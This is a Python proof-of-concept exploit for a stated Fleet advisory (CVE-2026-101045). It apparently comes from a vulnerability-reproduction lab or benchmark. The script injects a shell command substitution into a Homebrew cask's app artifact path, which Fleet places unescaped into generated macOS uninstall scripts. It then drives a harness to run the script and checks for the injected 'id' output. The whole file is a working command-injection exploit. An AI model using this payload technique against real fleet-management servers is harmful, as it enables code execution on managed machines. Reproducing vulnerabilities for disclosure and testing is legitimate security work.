#!/usr/bin/env python3
"""PoC for GHSA-fv3p-h7wv-2jgm / CVE-2026-101045.

Fleet-maintained-apps Homebrew cask metadata was interpolated into generated
macOS install/uninstall scripts without escaping shell metacharacters in
several double-quoted contexts.  This PoC drives the lab ingestion harness
that wraps the real Fleet ingester of the target release: it submits a cask
whose app artifact path carries a command substitution, then asks the harness
to execute the generated uninstall script the way fleetd would.

Evidence is the output of the injected `id` command plus the marker echoed by
the same payload.  The fixed ingester escapes the payload, so neither appears.
"""

import json
import sys
import urllib.error
import urllib.request

MARKER = "ONEDAY_FMA_RCE_9d41c2"
PAYLOAD = "$(id >&2; echo %s >&2; echo probe).app" % MARKER

CASK = {
    "token": "fma-lab-probe",
    "name": ["FMA Lab Probe"],
    "version": "1.0.0",
    "url": "https://example.invalid/FMAProbe.zip",
    "sha256": "0" * 64,
    "artifacts": [{"app": [PAYLOAD]}],
}

RAW_SINK = '"$APPDIR/' + PAYLOAD
ESCAPED_SINK = '"$APPDIR/\\' + PAYLOAD


def post(host, port, path, payload):
    url = "http://%s:%s%s" % (host, port, path)
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:  # connection refused, timeout, bad URL, ...
        print("ERROR: %s unreachable: %s" % (url, exc), file=sys.stderr)
        sys.exit(2)


def main():
    if len(sys.argv) != 3:
        print("usage: poc.py <host> <port>", file=sys.stderr)
        sys.exit(2)
    host, port = sys.argv[1], sys.argv[2]

    status, body = post(host, port, "/ingest", {"cask": CASK})
    if status != 200:
        print("ERROR: /ingest returned HTTP %d: %s" % (status, body[:300]), file=sys.stderr)
        sys.exit(2)
    try:
        ingest = json.loads(body)
        uninstall_script = ingest["uninstall_script"]
    except Exception as exc:
        print("ERROR: unexpected /ingest response (%s): %s" % (exc, body[:300]), file=sys.stderr)
        sys.exit(2)
    if not isinstance(uninstall_script, str) or not uninstall_script:
        print("ERROR: /ingest returned no uninstall script", file=sys.stderr)
        sys.exit(2)

    status, body = post(host, port, "/exploit", {"script": "uninstall", "cask": CASK})
    if status != 200:
        print("ERROR: /exploit returned HTTP %d: %s" % (status, body[:300]), file=sys.stderr)
        sys.exit(2)
    try:
        result = json.loads(body)
    except Exception as exc:
        print("ERROR: unexpected /exploit response (%s): %s" % (exc, body[:300]), file=sys.stderr)
        sys.exit(2)
    if result.get("ok") is not True:
        print("ERROR: harness reported failure: %s" % body[:300], file=sys.stderr)
        sys.exit(2)

    stderr = result.get("stderr") or ""
    stdout = result.get("stdout") or ""
    executed = result.get("executed")

    if "uid=" in stderr and MARKER in stderr and RAW_SINK in uninstall_script and ESCAPED_SINK not in uninstall_script:
        evidence = (
            "cask metadata reached the generated uninstall script unescaped "
            "(%s) and executing it ran the injected command on the target; "
            "executed=%s exit_code=%s stderr=%s"
            % (
                RAW_SINK,
                executed,
                result.get("exit_code"),
                " | ".join(line for line in (stdout + "\n" + stderr).splitlines() if line.strip()),
            )
        )
        print("ONEDAY-PROOF: " + evidence)
        sys.exit(0)

    print(
        "NOT VULNERABLE: injected command did not execute "
        "(escaped=%s stderr=%r)"
        % (ESCAPED_SINK in uninstall_script, stderr[:200]),
        file=sys.stderr,
    )
    sys.exit(1)


if __name__ == "__main__":
    main()
